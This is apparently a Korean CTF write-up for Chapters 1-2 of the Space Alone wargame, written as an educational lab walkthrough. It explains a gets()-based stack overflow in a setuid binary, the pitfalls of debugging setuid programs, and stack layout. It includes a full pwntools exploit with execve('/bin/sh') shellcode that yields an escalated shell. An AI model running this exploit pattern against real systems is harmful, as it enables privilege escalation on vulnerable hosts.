---
title: "Space Alone Write-up (1): Chapter 1-2 — Basic BOF와 Shellcode, 그리고 setuid 디버깅의 함정"
date: "2026-12-07"
category: "CTF/Wargame"
tags: [Pwnable, CTF, BOF, Shellcode, pwntools, LOB, Space Alone]
difficulty: "Beginner"
readTime: "12 min read"
summary: "LOB를 Ubuntu 22.04로 포팅한 워게임 Space Alone의 Chapter 1(Basic BOF)과 Chapter 2(Shellcode) 풀이 기록. 특히 Chapter 2에서 셸코드 익스가 계속 빗나간 원인 — setuid 바이너리라 gdb 디버깅이 막히고, 측정 환경과 실행 환경이 어긋나고, 결정적으로 페이로드 레이아웃을 잘못 잡았던 과정 — 을 삽질까지 그대로 남깁니다."
---

## 들어가며

**Space Alone**은 전설적인 워게임 [The Lord of BOF](https://github.com/hspace-io/Space_Alone)(LOB)를 Ubuntu 22.04 환경으로 포팅한 계승작이다. VirtualBox용 `.ova` 한 덩어리로 배포되고, `ssh chall@localhost -p 6022`(비번 `start`)로 접속해서 푼다. 총 10챕터이며 기법이 단계별로 올라간다.

| Chapter | 기법 |
|---|---|
| 1 | Basic BOF |
| 2 | Shellcode |
| 3 | Stack BOF |
| 4 | Basic ROP |
| 5 | BOF + ROP |
| 6 | Canary 우회 |
| 7 | OOB + GOT Overwrite |
| 8 | FSB |
| 9 | Stack Pivot |
| 10 | FSB + libc GOT Overwrite |

구조는 LOB와 똑같다. 각 챕터는 **setuid 바이너리**를 하나 주는데, 이 바이너리의 소유자가 바로 "다음 챕터 계정"이다. setuid 비트(`-rwsr-xr-x`) 덕분에 누가 실행하든 소유자 권한으로 돌아가고, 다음 비밀번호가 담긴 파일도 그 소유자만 읽을 수 있다. 따라서 **바이너리의 취약점을 터뜨려 다음 계정 권한의 셸을 얻고 → 그 권한으로 비번 파일을 읽어 → `next`로 넘어가는** 게 클리어 방식이다.

> 진행 명령: `story`(스토리), `chap`(현재 챕터), `status`(진행상황+비번), `next`(다음 챕터로 `su`).

---

## Chapter 1 — The Encrypted Message (Basic BOF)

- **현재 계정:** `The_Encrypted_Message`
- **다음 계정:** `Decoding_for_Escape`
- **바이너리:** `MV` (setuid), 소스 `MV.c`, 비번 파일 `.TOP_SECRET`

`ls -al`로 본 구조:

```
-rwsr-xr-x  1 Decoding_for_Escape  ...  16992  MV            # setuid 바이너리
-rw-r--r--  1 root                 ...         MV.c          # 소스
-rw-r--r--  1 Decoding_for_Escape  ...     37  .TOP_SECRET   # 다음 비번(37바이트)
```

![Chapter 1 홈 디렉터리: MV가 setuid(-rwsr-xr-x)이고 소유자·.TOP_SECRET이 다음 계정(Decoding_for_Escape)이다](/writeups/sa-ch1-files.png)

세 가지 단서로 공격 구도가 바로 읽힌다.

1. `MV`에 붙은 `s`(setuid) → 실행하면 `Decoding_for_Escape` 권한으로 돈다 = 권한 상승 통로.
2. `MV`와 `.TOP_SECRET`만 **다음 계정 소유** → "그 계정으로 넘어가라"는 신호.
3. `.TOP_SECRET` 37바이트 → 비번 한 줄 크기.

그런데 Chapter 1은 **튜토리얼**이라서 `.TOP_SECRET`의 권한이 `-rw-r--r--`, 즉 월드 리더블이었다. 그냥 읽혔다.

```
$ cat .TOP_SECRET
Password for chapter2
# simple_bof
```

![튜토리얼이라 .TOP_SECRET이 월드 리더블로 열려 Chapter 2 비번이 그대로 보인다](/writeups/sa-ch1-topsecret.png)

구조(바이너리 / 비번 파일 / `next`)를 익히라고 비번을 공개해둔 것. `# simple_bof`로 바로 넘어갔다.

```
$ next
Password: simple_bof      # 입력은 화면에 안 보임
```

### 그래도 BOF 원리는 짚고 간다

비번이 공짜여도 챕터 주제는 Basic BOF다. `MV`가 왜 취약한지 정리.

```
낮은 주소
┌─────────────────────────┐
│  입력 버퍼                │  ← 여기에 입력이 쓰인다
├─────────────────────────┤
│  저장된 RBP (8바이트)     │
├─────────────────────────┤
│  리턴 주소 (8바이트)      │  ← 함수가 끝나면 여기로 점프 ★
└─────────────────────────┘
높은 주소
```

경계 검사 없는 입력 함수(`gets` 등)는 버퍼 크기를 넘겨도 계속 쓴다. 버퍼를 넘치게 입력하면 **저장된 RBP를 지나 리턴 주소까지 덮어쓸 수 있고**, 함수가 리턴하는 순간 CPU는 내가 덮은 주소로 점프한다. 즉 **입력(데이터)으로 실행 흐름(코드)을 조종**하는 것. 이게 Chapter 2의 실전으로 이어진다.

---

## Chapter 2 — Decoding_for_Escape (Shellcode)

여기서부터 `.Real_Top_Secret`이 막혀서(Permission denied) **진짜 익스**가 필요하다.

- **현재 계정:** `Decoding_for_Escape`
- **다음 계정:** `Breaking_Through_for_Survival`
- **바이너리:** `File_Decoder` (setuid, i386 32비트)

![Chapter 2 홈: File_Decoder가 setuid이고 소유자·.Real_Top_Secret이 다음 계정(Breaking_Through_for_Survival)이다](/writeups/sa-ch2-files.png)

### 소스 분석

```c
char srl[30] = "3t267s77wh2djfi3mid2od2o329dw";   // 시리얼이 소스에 그대로 노출

int main() {
    char serial[256] = {0,};
    printf("Serial Number: ");
    gets(serial);                      // ★ 경계검사 없는 입력 → 스택 BOF
    if (strlen(serial) == 29) {
        if (strcmp(serial, srl) == 0) {
            print_file();              // .Real_Top_Secret 읽어 XOR 0x40 복호화 후 출력
        }
    }
}
```

![File_Decoder.c의 main: gets(serial)로 입력을 받고 strlen==29·strcmp 통과 시 print_file() 호출](/writeups/sa-ch2-source.png)

취약점이 세 겹으로 겹쳐 있다.

1. **`gets(serial)`** — 진짜 버그. `serial[256]`에 무제한 입력 → 스택 버퍼 오버플로우.
2. 시리얼 하드코딩 — 그냥 입력하면 검사 통과.
3. `.Real_Top_Secret`이 XOR 키(0x40)까지 소스에 노출 → 바이너리 없이도 복호화 가능.

챕터 주제는 Shellcode지만, 가장 먼저 눈에 띄는 공격은 **`gets` 오버플로우로 리턴 주소를 `print_file()`로 덮어 시리얼 검사를 통째로 건너뛰는** ret2func였다. 이걸로 비번은 금방 딸 수 있었다. 하지만 챕터 의도(셸코드 실행)대로 **직접 셸을 띄우는 익스**를 완성하기로 했고 — 여기서 긴 삽질이 시작됐다.

### 보호기법 확인

```
$ checksec --file=./File_Decoder
Arch:     i386-32-little
RELRO:    No RELRO
Stack:    No canary found
NX:       NX unknown - GNU_STACK missing
PIE:      No PIE (0x8048000)
Stack:    Executable
RWX:      Has RWX segments
```

![pwn checksec 결과: No canary, No PIE, Stack Executable, Has RWX segments](/writeups/sa-ch2-checksec.png)

카나리 없음, PIE 없음(주소 고정), 스택 실행 가능. 셸코드를 스택에 올려 실행하는 고전적 방식이 성립한다. `ASLR`도 꺼져 있어서(`randomize_va_space = 0`) 스택 주소가 고정이다.

### offset 찾기

pwntools `cyclic(400)`으로 고유 패턴을 입력에 넣고, 크래시 시점의 EIP에 들어간 4바이트를 `cyclic -l`로 역산해 오프셋을 찾았다. 단, **원본은 setuid라 gdb가 안 붙으니**(이 함정은 뒤에서 자세히) `cp`로 뜬 복사본 `/tmp/fd`로 측정했다. `nm`으로 `print_file` 주소(`0x080492b7`)도 함께 확인.

```
$ cp File_Decoder /tmp/fd
$ nm File_Decoder | grep -w print_file
080492b7 T print_file
$ gdb -q /tmp/fd
pwndbg> run < /tmp/pat          # /tmp/pat = cyclic(400)
Program received signal SIGSEGV
 EIP  0x63616172 ('raac')       # 패턴이 EIP에 그대로 → 리턴 주소 장악
 ESP  0xffffd4e0
```

EIP에 패턴(`raac`)이 떨어졌다 = 리턴 주소 완전 장악. 역산하면 **오프셋 268**이다.

![복사본 /tmp/fd를 gdb로 실행, cyclic 패턴이 EIP(raac)에 그대로 들어가 리턴 주소 장악을 확인했다](/writeups/sa-ch2-cyclic-crash.png)

### 삽질 1 — 주소를 잘못 찍었다

처음엔 "NOP 썰매 + 고정 스택 주소로 점프" 방식으로 짰다. 리턴 주소 뒤에 NOP 썰매와 셸코드를 두고, 리턴 주소를 썰매 중간으로 겨냥.

```python
payload  = b"A"*268
payload += p32(0xffffd6e0)   # 썰매 중간을 대충 겨냥
payload += b"\x90"*0x400 + shellcode
```

`id`를 쳐도 무응답. 주소가 빗나간 것이다. gdb로 정확한 스택 주소를 재려 했는데 —

### 삽질 2 — setuid 바이너리는 gdb로 못 붙는다 (핵심 함정)

원본 `File_Decoder`를 gdb로 실행하자 메모리 접근이 전부 깨졌다.

```
warning: opening /proc/PID/mem file ... Permission denied (13)
warning: Unable to find dynamic linker breakpoint function.
Cannot access memory at address 0x8049160
...
x/8wx $esp
0xffffd550:  Cannot access memory at address 0xffffd550
```

![setuid 원본을 gdb로 실행하면 /proc/PID/mem Permission denied로 레지스터·스택을 읽지 못한다](/writeups/sa-ch2-gdb-setuid-fail.png)

**setuid 바이너리는 보안상 ptrace/디버깅이 제한**된다. 그래서 그동안의 모든 gdb 측정이 무의미했던 것. 복사본(`cp`하면 setuid 비트가 떨어진다)으로만 디버깅이 됐는데, 이번엔 또 다른 함정이 있었다.

### 삽질 3 — 측정 환경 ≠ 실행 환경

복사본 `/tmp/fd`로 측정하면 스택 주소가 `0xffffd4e0` 근처였다. 그런데:

- 복사본은 `argv[0]`가 `"/tmp/fd"`(7글자), 실제 실행은 `"./File_Decoder"`(14글자) → **argv 길이 차이만큼 스택이 밀린다.**
- pwntools로 `env={}`(환경 비움)로 돌렸더니 스택이 **완전히 다른 영역**으로 이동 → 측정값(환경 있음)과 어긋남.

이걸 모르고 주소 범위를 넓혀 **브루트포스**를 여러 번 돌렸지만 전부 실패했다. `env` 상속으로 조건을 맞춰도 안 됐다. 이쯤 되니 "익스 방향 자체가 틀린 것 아닌가" 하는 의심이 들었고 — 정답이었다.

### 원인 — 페이로드 레이아웃이 틀렸다

[공식 Write-up](https://blog.hspace.io/posts/space-alone-write-up_1-to-5/)을 확인하고 나서야 알았다. 정답 구조는 내 것과 **정반대**였다.

- **내가 한 것:** `[패딩][리턴주소][NOP 썰매][셸코드]` → 셸코드를 리턴 주소 **뒤(아래 주소)**에 두고, 리턴 주소를 그쪽으로 점프.
- **정답:** `[NOP 썰매][셸코드][패딩][리턴주소]` → 셸코드를 리턴 주소 **앞(버퍼 안)**에 두고, 리턴 주소를 그 앞의 NOP 썰매로 **되돌려** 점프.

왜 되돌려 점프가 맞는가? 리턴 주소 뒤쪽 스택은 함수 에필로그와 셸코드 자신의 `push`들이 건드려서 꼬리가 깨지기 쉽다. 반면 버퍼 안(리턴 주소 앞)의 셸코드는 안정적이다. 저자도 "단일 썰매를 셸코드 앞에만 두니 꼬리가 깨져서, 썰매를 셸코드 앞뒤로 쪼갰다"고 적어뒀다.

결정적으로, 공식 Write-up의 리턴 주소 `0xffffd400`은 우리가 복사본으로 잰 값(버퍼 시작 ≈ `0xffffd3d0`, 썰매 범위에 `0xffffd400` 포함)과 **거의 정확히 일치**했다. 주소는 처음부터 맞았는데, 셸코드를 엉뚱한 쪽에 둬서 거기엔 아무것도 없었던 것이다.

### 최종 익스

```python
from pwn import *
context.arch = 'i386'

p = process('./File_Decoder', stdin=PTY, stdout=PTY)

# execve("/bin/sh") 25바이트
sc  = bytes.fromhex("31c050682f2f7368682f62696e89e3505389e189c2b00bcd80")
buf = 0xffffd400                       # 버퍼 안 NOP 썰매 한가운데 (ASLR off라 고정)

payload  = b'\x90' * (0xb0 - len(sc))  # NOP 썰매 151바이트
payload += sc                          # 셸코드 25바이트
payload += b'A' * 0x50                  # 패딩 80
payload += b'B' * 12                    # 12  → 리턴 주소가 offset 268에 위치
payload += p32(buf)                     # 리턴 주소 = 썰매로 되돌아 점프

p.sendlineafter(b'Serial Number: ', payload)
p.interactive()
```

`151 + 25 + 80 + 12 = 268` 바이트 뒤에 리턴 주소가 놓인다. 실행하면 셸이 뜬다:

```
$ id
uid=503(Breaking_Through_for_Survival) gid=502(Decoding_for_Escape) groups=502(Decoding_for_Escape)
```

![sol.py 실행 → 셸 획득. id가 Breaking_Through_for_Survival(uid 503)로 상승했다](/writeups/sa-ch2-shell.png)

uid가 다음 계정 `Breaking_Through_for_Survival`로 상승했다. 이어서 `status`로 `.Real_Top_Secret`에 담긴 Chapter 3 비번을 확인해 **Chapter 3로 진입**했다. (다음 챕터 비번은 스포일러라 생략.)

---

## 이번 두 챕터에서 배운 것

- **setuid 바이너리는 그 자리에서 gdb로 디버깅되지 않는다.** 반드시 복사본(setuid 떨어진)으로 분석해야 한다.
- **측정 환경과 실행 환경을 일치시켜라.** `argv[0]` 길이, 환경변수(`env`) 유무만으로도 스택 주소가 수십~수백 바이트 밀린다. 이게 로컬 익스 주소가 안 맞는 단골 원인이다.
- **스택 셸코드는 리턴 주소 "앞" 버퍼에 두고 되돌려 점프하는 게 안정적이다.** 리턴 주소 뒤는 에필로그/셸코드 `push`에 꼬리가 깨지기 쉽다.
- 주소가 안 맞을 때 무작정 브루트포스를 돌리기 전에, **레이아웃 자체가 맞는지**부터 의심하자. 이번엔 주소는 처음부터 맞았는데 구조가 틀렸다.

Chapter 3(Stack BOF)부터는 이어서 작성한다.

> 참고: [Space Alone 저장소](https://github.com/hspace-io/Space_Alone) · [공식 Write-up (Ch 1-5)](https://blog.hspace.io/posts/space-alone-write-up_1-to-5/)
